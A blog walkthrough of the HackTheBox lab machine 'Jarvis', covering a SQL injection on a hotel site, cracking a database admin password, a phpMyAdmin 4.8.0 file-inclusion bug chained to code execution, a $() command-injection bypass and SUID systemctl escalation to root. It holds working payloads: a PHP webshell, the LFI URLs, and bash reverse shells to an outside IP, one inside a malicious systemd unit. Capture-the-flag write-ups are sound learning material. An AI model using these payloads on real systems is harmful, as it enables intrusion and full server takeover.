---
title: "Hackthebox Jarvis Walkthrough"
description: "Hackthebox Jarvis Walkthrough"
date: 2026-12-30 22:45:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Jarvis,Walkthrough,Linux]
image :
    path : /assets/img/jarvis/banner.png
---

- Jarvis is a Linux Medium Level Machine . we start with a SQL injection in a hotel booking page , crack a database admin hash , abuse the old phpMyAdmin 4.8 LFI + log-poisoning bug for code execution , then jump from `www-data` to `pepper` through a `$()` command-injection in a sudo script , and finally use a SUID `systemctl` to get root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- standard nmap to begin .

```
$ nmap -sC -sV -p- 10.129.229.137 --min-rate=5000 -oN jarvis.nmap

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.4p1 Debian 10+deb9u6
80/tcp    open  http    Apache httpd 2.4.25 ((Debian))
|_http-title: Stark Hotel
64999/tcp open  http    Apache httpd 2.4.25 ((Debian))
```

- port `80` is a "Stark Hotel" booking site , and there is a second web server on `64999` . that high port is a little trap , if you request it a few times it bans your IP for a while ("IronWAF") , so i leave it alone and focus on `80` .

![](/assets/img/jarvis/20260101183459.png)

![](/assets/img/jarvis/20260101183540.png)

- directory brute forcing turns up a `phpmyadmin/` install , and browsing the site i notice the room pages load through a `cod` parameter , `room.php?cod=1` . that parameter looks injectable .

![](/assets/img/jarvis/20260101183443.png)

![](/assets/img/jarvis/20260101183606.png)

![](/assets/img/jarvis/20260101185428.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i save the request and throw sqlmap at the `cod` parameter . it confirms a MySQL/MariaDB backend injectable via boolean , time and UNION , so i pull the database users and their password hashes .

```
$ sqlmap -r req.txt --level 5 --risk 3 --passwords

[INFO] cracked password 'imissyou' for user 'DBadmin'
database management system users password hashes:
[*] DBadmin [1]:
    password hash: *2D2B7A5E4E637B8FBA1D17F40318F277D29964D0
    clear-text password: imissyou
```

- so we have `DBadmin : imissyou` , which gets me straight into the phpMyAdmin panel .

![](/assets/img/jarvis/20260101191133.png)

![](/assets/img/jarvis/20260101191230.png)

![](/assets/img/jarvis/20260101191316.png)

- the phpMyAdmin version here is `4.8.0` , which is vulnerable to `CVE-2018-12613` , a local file inclusion that can be chained into RCE . the LFI itself uses a double-encoded question mark to bypass the file whitelist .

```
http://supersecurehotel.htb/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../../etc/passwd
```

![](/assets/img/jarvis/20260101202013.png)

![](/assets/img/jarvis/20260101203137.png)

- the RCE trick is session poisoning . everything you run in phpMyAdmin , including raw SQL , gets written into your PHP session file on disk . so i run a query whose text is PHP code , which "poisons" my session file with a webshell .

```
SELECT '<?php system($_GET["cmd"]); ?>'
```

![](/assets/img/jarvis/20260101203319.png)

![](/assets/img/jarvis/20260101203333.png)

- then i point the LFI at my own session file (`/var/lib/php/sessions/sess_<PHPSESSID>`) instead of `/etc/passwd` . because `include()` executes whatever PHP it finds , my poisoned code runs , and now i have command execution through the `cmd` parameter .

```
http://supersecurehotel.htb/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../../var/lib/php/sessions/sess_<id>&cmd=whoami
```

![](/assets/img/jarvis/20260101203515.png)

![](/assets/img/jarvis/20260101203707.png)

- from there it is a simple bash reverse shell back to my listener , and i land as `www-data` .

```
$ bash -c 'bash -i >& /dev/tcp/10.10.14.39/4444 0>&1'

www-data@jarvis:/var/www/html$ whoami
www-data
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation — www-data to pepper</b></span>
-----

- checking sudo rights for `www-data` .

```
www-data@jarvis:/tmp$ sudo -l

User www-data may run the following commands on jarvis:
    (pepper : ALL) NOPASSWD: /var/www/Admin-Utilities/simpler.py
```

- so i can run `simpler.py` as `pepper` . reading the script , the `-p` option asks for an IP and passes it straight into `os.system('ping ' + command)` . there is a blacklist , but look at what it blocks .

```python
def exec_ping():
    forbidden = ['&', ';', '-', '`', '||', '|']
    command = input('Enter an IP: ')
    for i in forbidden:
        if i in command:
            print('Got you')
            exit()
    os.system('ping ' + command)
```

- it blocks pipes , semicolons and backticks , but it forgot about `$()` command substitution . so i just feed it `$(/bin/bash)` and the ping call spawns a shell as pepper .

```
www-data@jarvis:/tmp$ sudo -u pepper /var/www/Admin-Utilities/simpler.py -p
Enter an IP: $(/bin/bash)
pepper@jarvis:/tmp$ whoami
pepper
pepper@jarvis:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation — pepper to root</b></span>
-----

- running linpeas as pepper , the standout finding is that `/bin/systemctl` is SUID root and owned by the `pepper` group .

```
-rwsr-x--- 1 root pepper 171K Jun 29  2022 /bin/systemctl
```

- that is an instant win . systemctl runs service units , and if i can run it as root i can define a service that runs anything i want as root . so i write a tiny service unit that fires a reverse shell .

```
[Unit]
Description=roooooooooot

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.39/4445 0>&1'

[Install]
WantedBy=multi-user.target
```

- then i enable and start it with the SUID systemctl , which executes my `ExecStart` as root .

```
pepper@jarvis:~$ /bin/systemctl enable /home/pepper/root.service
pepper@jarvis:~$ /bin/systemctl start root
```

- my listener catches a root shell and i grab the final flag .

```
root@jarvis:/# cat /root/root.txt
```

- and that's Jarvis done . it packs a lot into one medium box , a textbook SQLi , the phpMyAdmin 4.8 LFI-to-RCE with session poisoning , a blacklist that forgets `$()` , and the classic SUID systemctl escalation . the `$()` bypass is a great reminder that character blacklists almost always miss something .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
